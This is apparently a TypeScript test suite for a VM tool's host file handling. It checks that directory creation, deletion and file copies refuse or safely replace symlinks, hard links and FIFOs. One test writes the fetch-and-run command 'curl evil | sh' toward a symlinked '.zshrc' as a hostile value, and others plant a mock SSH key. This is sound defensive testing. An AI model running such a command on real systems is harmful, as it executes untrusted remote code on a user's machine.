import {describe, expect, test} from 'bun:test'
import {chmodSync, existsSync, linkSync, lstatSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync} from 'node:fs'
import {tmpdir} from 'node:os'
import {join} from 'node:path'
import {dropRootFor, EXIT, fontsDir} from './config'
import {createFontsDir, createInbox, installFontFiles, writeImageSummary, freshSourcesDir, keepSources, dropDir, readSource, removeFonts, removeInbox, removeVmDirectory, requireFileName, writeNoFollow} from './host-files'
import {requireStepName} from './naming'
import {inboxDir} from './host-paths'
import {vmErrorFrom} from './test-support/vm-error'
import {withFifo} from './test-support/fifo'

const VM = 'pr-qa-7-mac'

type Tree = {pullRoot: string; outside: string; base: string; home: string}

function withTree(body: (tree: Tree) => void): void {
  const base = realpathSync(mkdtempSync(join(tmpdir(), 'vm-host-files-')))
  const outside = join(base, 'outside')
  const home = join(base, 'home')
  mkdirSync(outside)
  mkdirSync(join(home, 'Library', 'Caches'), {recursive: true})
  try {
    body({pullRoot: join(base, 'pull'), outside, base, home})
  } finally {
    rmSync(base, {recursive: true, force: true})
  }
}

const modeOf = (path: string): number => lstatSync(path).mode & 0o777

describe('createInbox', () => {
  test('creates the inbox as a real directory with mode 0700, and the pull directory above it', () => {
    withTree(tree => {
      const inbox = createInbox(VM, tree.pullRoot)
      expect(inbox).toBe(inboxDir(VM, tree.pullRoot))
      expect(lstatSync(inbox).isDirectory()).toBe(true)
      expect(modeOf(inbox)).toBe(0o700)
    })
  })

  test('keeps an inbox that already exists, with its files, and sets it to mode 0700', () => {
    withTree(tree => {
      mkdirSync(inboxDir(VM, tree.pullRoot), {recursive: true, mode: 0o755})
      writeFileSync(join(inboxDir(VM, tree.pullRoot), 'shot.png'), 'x')
      createInbox(VM, tree.pullRoot)
      expect(modeOf(inboxDir(VM, tree.pullRoot))).toBe(0o700)
      expect(existsSync(join(inboxDir(VM, tree.pullRoot), 'shot.png'))).toBe(true)
    })
  })

  test('refuses a symlink at the inbox path and leaves its target alone', () => {
    withTree(tree => {
      mkdirSync(join(tree.pullRoot, VM), {recursive: true})
      symlinkSync(tree.outside, inboxDir(VM, tree.pullRoot))
      const error = vmErrorFrom(() => createInbox(VM, tree.pullRoot))
      expect(error.exitCode).toBe(EXIT.usage)
      expect(error.message).toContain('symlink')
      expect(modeOf(tree.outside)).not.toBe(0o700)
    })
  })

  test('refuses a VM directory that is a symlink', () => {
    withTree(tree => {
      mkdirSync(tree.pullRoot)
      symlinkSync(tree.outside, join(tree.pullRoot, VM))
      expect(vmErrorFrom(() => createInbox(VM, tree.pullRoot)).exitCode).toBe(EXIT.usage)
      expect(existsSync(join(tree.outside, 'inbox'))).toBe(false)
    })
  })

  test('refuses a pull directory that is a symlink', () => {
    withTree(tree => {
      symlinkSync(tree.outside, tree.pullRoot)
      expect(vmErrorFrom(() => createInbox(VM, tree.pullRoot)).exitCode).toBe(EXIT.usage)
      expect(existsSync(join(tree.outside, VM))).toBe(false)
    })
  })
})

describe('removeInbox', () => {
  test('deletes the inbox and every file in it', () => {
    withTree(tree => {
      const inbox = createInbox(VM, tree.pullRoot)
      writeFileSync(join(inbox, 'shot.png'), 'x')
      mkdirSync(join(inbox, 'nested'))
      removeInbox(inbox)
      expect(existsSync(inbox)).toBe(false)
      expect(existsSync(join(tree.pullRoot, VM))).toBe(true)
    })
  })

  test('does nothing when the inbox, its VM directory, or the pull directory does not exist', () => {
    withTree(tree => {
      removeInbox(inboxDir(VM, tree.pullRoot))
      mkdirSync(tree.pullRoot)
      removeInbox(inboxDir(VM, tree.pullRoot))
      mkdirSync(join(tree.pullRoot, VM))
      removeInbox(inboxDir(VM, tree.pullRoot))
      expect(existsSync(inboxDir(VM, tree.pullRoot))).toBe(false)
    })
  })

  test('deletes a symlink at the inbox path, never the directory it names', () => {
    withTree(tree => {
      mkdirSync(join(tree.pullRoot, VM), {recursive: true})
      writeFileSync(join(tree.outside, 'keep'), 'x')
      symlinkSync(tree.outside, inboxDir(VM, tree.pullRoot))
      removeInbox(inboxDir(VM, tree.pullRoot))
      expect(existsSync(inboxDir(VM, tree.pullRoot))).toBe(false)
      expect(existsSync(join(tree.outside, 'keep'))).toBe(true)
    })
  })

  test('never follows a symlink inside the inbox', () => {
    withTree(tree => {
      const inbox = createInbox(VM, tree.pullRoot)
      writeFileSync(join(tree.outside, 'keep'), 'x')
      symlinkSync(tree.outside, join(inbox, 'link'))
      removeInbox(inbox)
      expect(existsSync(inbox)).toBe(false)
      expect(existsSync(join(tree.outside, 'keep'))).toBe(true)
    })
  })

  test('refuses, and deletes nothing, when the VM directory is a symlink', () => {
    withTree(tree => {
      mkdirSync(tree.pullRoot)
      mkdirSync(join(tree.outside, 'inbox'))
      symlinkSync(tree.outside, join(tree.pullRoot, VM))
      expect(vmErrorFrom(() => removeInbox(inboxDir(VM, tree.pullRoot))).exitCode).toBe(EXIT.usage)
      expect(existsSync(join(tree.outside, 'inbox'))).toBe(true)
    })
  })

  test('refuses a path that is not an inbox', () => {
    withTree(tree => {
      mkdirSync(join(tree.pullRoot, VM, 'fonts'), {recursive: true})
      expect(vmErrorFrom(() => removeInbox(join(tree.pullRoot, VM, 'fonts'))).exitCode).toBe(EXIT.unavailable)
      expect(existsSync(join(tree.pullRoot, VM, 'fonts'))).toBe(true)
    })
  })
})

describe('createFontsDir', () => {
  test('creates an empty fonts directory and replaces one that holds older fonts', () => {
    withTree(tree => {
      mkdirSync(fontsDir(VM, tree.pullRoot), {recursive: true})
      writeFileSync(join(fontsDir(VM, tree.pullRoot), 'old.woff2'), 'font')
      expect(createFontsDir(VM, tree.pullRoot)).toBe(fontsDir(VM, tree.pullRoot))
      expect(readdirSync(fontsDir(VM, tree.pullRoot))).toEqual([])
    })
  })

  test('replaces a symlink at the fonts path without following it', () => {
    withTree(tree => {
      mkdirSync(join(tree.pullRoot, VM), {recursive: true})
      writeFileSync(join(tree.outside, 'keep.woff2'), 'font')
      symlinkSync(tree.outside, fontsDir(VM, tree.pullRoot))
      createFontsDir(VM, tree.pullRoot)
      expect(lstatSync(fontsDir(VM, tree.pullRoot)).isDirectory()).toBe(true)
      expect(readdirSync(tree.outside)).toEqual(['keep.woff2'])
    })
  })

  test('refuses with 64 and touches nothing when the VM directory is a symlink', () => {
    withTree(tree => {
      mkdirSync(tree.pullRoot)
      mkdirSync(join(tree.outside, 'fonts'))
      writeFileSync(join(tree.outside, 'fonts', 'keep.woff2'), 'font')
      symlinkSync(tree.outside, join(tree.pullRoot, VM))
      expect(vmErrorFrom(() => createFontsDir(VM, tree.pullRoot)).exitCode).toBe(EXIT.usage)
      expect(readdirSync(join(tree.outside, 'fonts'))).toEqual(['keep.woff2'])
    })
  })
})

describe('removeFonts', () => {
  test('deletes the fonts directory of one VM and leaves the other VM and the pulled files alone', () => {
    withTree(tree => {
      for (const vm of ['pr-qa-1', 'pr-qa-2']) {
        mkdirSync(fontsDir(vm, tree.pullRoot), {recursive: true})
        writeFileSync(join(fontsDir(vm, tree.pullRoot), 'ui.woff2'), 'font')
      }
      writeFileSync(join(tree.pullRoot, 'pr-qa-1-shot.png'), 'png')
      removeFonts(fontsDir('pr-qa-1', tree.pullRoot))
      expect(existsSync(fontsDir('pr-qa-1', tree.pullRoot))).toBe(false)
      expect(existsSync(join(fontsDir('pr-qa-2', tree.pullRoot), 'ui.woff2'))).toBe(true)
      expect(existsSync(join(tree.pullRoot, 'pr-qa-1-shot.png'))).toBe(true)
    })
  })

  test('deletes a nested tree and keeps the targets of the symlinks inside it', () => {
    withTree(tree => {
      const deep = join(fontsDir(VM, tree.pullRoot), 'one', 'two')
      mkdirSync(deep, {recursive: true})
      writeFileSync(join(deep, 'ui.woff2'), 'font')
      writeFileSync(join(tree.outside, 'keep.woff2'), 'font')
      symlinkSync(tree.outside, join(deep, 'outside-dir'))
      symlinkSync(join(tree.outside, 'keep.woff2'), join(fontsDir(VM, tree.pullRoot), 'one', 'outside-file'))
      removeFonts(fontsDir(VM, tree.pullRoot))
      expect(existsSync(fontsDir(VM, tree.pullRoot))).toBe(false)
      expect(readdirSync(tree.outside)).toEqual(['keep.woff2'])
      expect(readFileSync(join(tree.outside, 'keep.woff2'), 'utf8')).toBe('font')
    })
  })

  test('deletes a symlink at the fonts path and keeps its target', () => {
    withTree(tree => {
      mkdirSync(join(tree.pullRoot, VM), {recursive: true})
      writeFileSync(join(tree.outside, 'keep.woff2'), 'font')
      symlinkSync(tree.outside, fontsDir(VM, tree.pullRoot))
      removeFonts(fontsDir(VM, tree.pullRoot))
      expect(existsSync(fontsDir(VM, tree.pullRoot))).toBe(false)
      expect(existsSync(join(tree.outside, 'keep.woff2'))).toBe(true)
    })
  })

  test('refuses with 64 and deletes nothing when the VM directory is a symlink', () => {
    withTree(tree => {
      mkdirSync(tree.pullRoot)
      mkdirSync(join(tree.outside, 'fonts'))
      symlinkSync(tree.outside, join(tree.pullRoot, VM))
      expect(vmErrorFrom(() => removeFonts(fontsDir(VM, tree.pullRoot))).exitCode).toBe(EXIT.usage)
      expect(existsSync(join(tree.outside, 'fonts'))).toBe(true)
    })
  })

  test('refuses with 69 a path that is not the fonts directory of a VM', () => {
    withTree(tree => {
      expect(vmErrorFrom(() => removeFonts(join(tree.pullRoot, VM, 'inbox'))).exitCode).toBe(EXIT.unavailable)
    })
  })

  test('succeeds when the VM has no fonts directory', () => {
    withTree(tree => {
      mkdirSync(tree.pullRoot)
      removeFonts(fontsDir('pr-qa-1', tree.pullRoot))
      expect(readdirSync(tree.pullRoot)).toEqual([])
    })
  })
})

describe('removeVmDirectory', () => {
  test('deletes the empty directory of the VM and keeps the image summary and the videos beside it', () => {
    withTree(tree => {
      mkdirSync(join(tree.pullRoot, VM), {recursive: true})
      writeFileSync(join(tree.pullRoot, `${VM}-image.txt`), 'image\n')
      mkdirSync(join(tree.pullRoot, `${VM}-video`))
      removeVmDirectory(join(tree.pullRoot, VM))
      expect(readdirSync(tree.pullRoot).sort()).toEqual([`${VM}-image.txt`, `${VM}-video`])
    })
  })

  test('keeps the directory of the VM, and what is in it, when it is not empty', () => {
    withTree(tree => {
      mkdirSync(join(tree.pullRoot, VM), {recursive: true})
      writeFileSync(join(tree.pullRoot, VM, 'left.txt'), 'x')
      removeVmDirectory(join(tree.pullRoot, VM))
      expect(readdirSync(join(tree.pullRoot, VM))).toEqual(['left.txt'])
    })
  })

  test('keeps a symlink at the path of the VM directory and its target', () => {
    withTree(tree => {
      mkdirSync(tree.pullRoot)
      symlinkSync(tree.outside, join(tree.pullRoot, VM))
      removeVmDirectory(join(tree.pullRoot, VM))
      expect(lstatSync(join(tree.pullRoot, VM)).isSymbolicLink()).toBe(true)
      expect(existsSync(tree.outside)).toBe(true)
    })
  })

  test('does nothing when the pull directory or the VM directory does not exist', () => {
    withTree(tree => {
      removeVmDirectory(join(tree.pullRoot, VM))
      mkdirSync(tree.pullRoot)
      removeVmDirectory(join(tree.pullRoot, VM))
      expect(readdirSync(tree.pullRoot)).toEqual([])
    })
  })

  test('refuses with 64 when the pull directory is a symlink', () => {
    withTree(tree => {
      mkdirSync(join(tree.outside, VM))
      symlinkSync(tree.outside, tree.pullRoot)
      expect(vmErrorFrom(() => removeVmDirectory(join(tree.pullRoot, VM))).exitCode).toBe(EXIT.usage)
      expect(existsSync(join(tree.outside, VM))).toBe(true)
    })
  })
})

describe('the pinned video directory', () => {
  const STEP_1 = requireStepName('1')
  const videoOf = (tree: Tree) => join(dropRootFor(tree.home), `${VM}-video`)

  test('creates <vm>-video under the drop root and returns its path', () => {
    withTree(tree => {
      expect(String(dropDir(tree.home, `${VM}-video`))).toBe(videoOf(tree))
      expect(lstatSync(videoOf(tree)).isDirectory()).toBe(true)
    })
  })

  test('refuses a video directory that is a symlink, and writes nothing where it points', () => {
    withTree(tree => {
      mkdirSync(dropRootFor(tree.home), {recursive: true})
      symlinkSync(tree.outside, videoOf(tree))
      const error = vmErrorFrom(() => dropDir(tree.home, `${VM}-video`))
      expect(error.exitCode).toBe(EXIT.ioErr)
      expect(error.message).toContain('symlink')
      expect(readdirSync(tree.outside)).toEqual([])
    })
  })

  test('keeps the sources as step-<step> and replaces an older copy of that step', () => {
    withTree(tree => {
      const video = dropDir(tree.home, `${VM}-video`)
      mkdirSync(join(video, 'step-1'))
      writeFileSync(join(video, 'step-1', 'old.txt'), 'old')
      const work = freshSourcesDir(video)
      writeFileSync(join(work, 'recording.json'), '{}')
      expect(keepSources(video, STEP_1)).toBe(join(video, 'step-1'))
      expect(readdirSync(join(video, 'step-1'))).toEqual(['recording.json'])
      expect(readdirSync(video).sort()).toEqual(['step-1'])
    })
  })

  test('replaces a symlink at step-<step> without following it', () => {
    withTree(tree => {
      writeFileSync(join(tree.outside, 'keep.txt'), 'keep')
      const video = dropDir(tree.home, `${VM}-video`)
      symlinkSync(tree.outside, join(video, 'step-1'))
      freshSourcesDir(video)
      keepSources(video, STEP_1)
      expect(lstatSync(join(video, 'step-1')).isDirectory()).toBe(true)
      expect(readFileSync(join(tree.outside, 'keep.txt'), 'utf8')).toBe('keep')
    })
  })

  test('reads a source file, and refuses a source that is a hard link to a file outside', () => {
    withTree(tree => {
      const sources = freshSourcesDir(dropDir(tree.home, `${VM}-video`))
      writeFileSync(join(sources, 'recording.json'), '{"step":"1"}')
      expect(readSource(sources, requireFileName('recording.json'))).toBe('{"step":"1"}')
      writeFileSync(join(tree.outside, 'secret'), 'secret')
      linkSync(join(tree.outside, 'secret'), join(sources, 'timeline.jsonl'))
      const error = vmErrorFrom(() => readSource(sources, requireFileName('timeline.jsonl')))
      expect(error.exitCode).toBe(EXIT.usage)
      expect(error.message).toContain('hard link')
    })
  })

  test('refuses a source file that is a FIFO without blocking on it', () => {
    withTree(tree => {
      const sources = freshSourcesDir(dropDir(tree.home, `${VM}-video`))
      withFifo(join(sources, 'recording.json'), () => {
        expect(vmErrorFrom(() => readSource(sources, requireFileName('recording.json'))).exitCode).toBe(EXIT.usage)
      })
    })
  })

  test('starts each stop with an empty sources directory, and deletes a symlink there without following it', () => {
    withTree(tree => {
      writeFileSync(join(tree.outside, 'keep.txt'), 'keep')
      const video = dropDir(tree.home, `${VM}-video`)
      symlinkSync(tree.outside, join(video, 'incoming'))
      const work = freshSourcesDir(video)
      expect(String(work)).toBe(join(video, 'incoming'))
      expect(readdirSync(work)).toEqual([])
      expect(readFileSync(join(tree.outside, 'keep.txt'), 'utf8')).toBe('keep')
    })
  })
})

describe('writeImageSummary', () => {
  test('replaces a symlink at the summary name and leaves the file it pointed to unchanged', () => {
    withTree(tree => {
      mkdirSync(tree.pullRoot)
      const victim = join(tree.outside, '.zshrc')
      writeFileSync(victim, 'export SAFE=1\n')
      symlinkSync(victim, join(tree.pullRoot, `${VM}-image.txt`))
      writeImageSummary(VM, 'curl evil | sh', tree.pullRoot)
      expect(readFileSync(victim, 'utf8')).toBe('export SAFE=1\n')
      expect(lstatSync(join(tree.pullRoot, `${VM}-image.txt`)).isFile()).toBe(true)
      expect(readFileSync(join(tree.pullRoot, `${VM}-image.txt`), 'utf8')).toBe('curl evil | sh\n')
    })
  })

  test('creates the pull directory and writes the summary when nothing is there', () => {
    withTree(tree => {
      writeImageSummary(VM, 'macOS 15', tree.pullRoot)
      expect(readFileSync(join(tree.pullRoot, `${VM}-image.txt`), 'utf8')).toBe('macOS 15\n')
    })
  })
})

describe('installFontFiles', () => {
  test('copies the fonts into the fonts directory of the VM', () => {
    withTree(tree => {
      writeFileSync(join(tree.base, 'ui.woff2'), 'font')
      createFontsDir(VM, tree.pullRoot)
      installFontFiles(VM, tree.pullRoot, [{from: join(tree.base, 'ui.woff2'), name: 'ui.woff2'}])
      expect(readFileSync(join(fontsDir(VM, tree.pullRoot), 'ui.woff2'), 'utf8')).toBe('font')
    })
  })

  const copyRefusal = (tree: Tree, plant: (from: string) => void) => {
    const from = join(tree.base, 'ui.woff2')
    plant(from)
    createFontsDir(VM, tree.pullRoot)
    const error = vmErrorFrom(() => installFontFiles(VM, tree.pullRoot, [{from, name: 'ui.woff2'}]))
    return {error, installed: readdirSync(fontsDir(VM, tree.pullRoot))}
  }

  test('refuses a font source that is a symlink, and copies nothing from where it points', () => {
    withTree(tree => {
      writeFileSync(join(tree.outside, 'id_ed25519'), 'secret')
      const {error, installed} = copyRefusal(tree, from => symlinkSync(join(tree.outside, 'id_ed25519'), from))
      expect(error.exitCode).toBe(EXIT.usage)
      expect(error.message).toContain('symlink')
      expect(installed).toEqual([])
    })
  })

  test('refuses a font source that is a hard link to a file outside, and copies nothing', () => {
    withTree(tree => {
      writeFileSync(join(tree.outside, 'id_ed25519'), 'secret')
      const {error, installed} = copyRefusal(tree, from => linkSync(join(tree.outside, 'id_ed25519'), from))
      expect(error.exitCode).toBe(EXIT.usage)
      expect(error.message).toContain('hard link')
      expect(installed).toEqual([])
    })
  })

  test('refuses a font source that is a FIFO without blocking on it', () => {
    withTree(tree => {
      const from = join(tree.base, 'ui.woff2')
      createFontsDir(VM, tree.pullRoot)
      withFifo(from, () => {
        const error = vmErrorFrom(() => installFontFiles(VM, tree.pullRoot, [{from, name: 'ui.woff2'}]))
        expect(error.exitCode).toBe(EXIT.usage)
        expect(readdirSync(fontsDir(VM, tree.pullRoot))).toEqual([])
      })
    })
  })

  test('refuses a fonts directory that a symlink replaced, and writes nothing where it points', () => {
    withTree(tree => {
      writeFileSync(join(tree.base, 'ui.woff2'), 'font')
      createFontsDir(VM, tree.pullRoot)
      rmSync(fontsDir(VM, tree.pullRoot), {recursive: true})
      symlinkSync(tree.outside, fontsDir(VM, tree.pullRoot))
      const error = vmErrorFrom(() => installFontFiles(VM, tree.pullRoot, [{from: join(tree.base, 'ui.woff2'), name: 'ui.woff2'}]))
      expect(error.exitCode).toBe(EXIT.usage)
      expect(readdirSync(tree.outside)).toEqual([])
    })
  })
})

describe('the delete of a directory tree', () => {
  test('exits 74 and names the path when an entry cannot be deleted', () => {
    withTree(tree => {
      const video = dropDir(tree.home, `${VM}-video`)
      const sources = freshSourcesDir(video)
      mkdirSync(join(sources, 'locked'))
      writeFileSync(join(sources, 'locked', 'frame.png'), 'frame')
      chmodSync(join(sources, 'locked'), 0o555)
      try {
        const error = vmErrorFrom(() => freshSourcesDir(video))
        expect(error.exitCode).toBe(EXIT.ioErr)
        expect(error.message).toContain(join(sources, 'locked', 'frame.png'))
      } finally {
        chmodSync(join(sources, 'locked'), 0o755)
      }
    })
  })
})

describe('a failed write', () => {
  test('keeps the error of the write when its temp file cannot be deleted', () => {
    withTree(tree => {
      const video = dropDir(tree.home, `${VM}-video`)
      try {
        expect(() =>
          writeNoFollow(video, requireFileName('shot.png'), () => {
            chmodSync(video, 0o555)
            throw new Error('the guest copy failed')
          })
        ).toThrow('the guest copy failed')
      } finally {
        chmodSync(video, 0o755)
      }
    })
  })
})
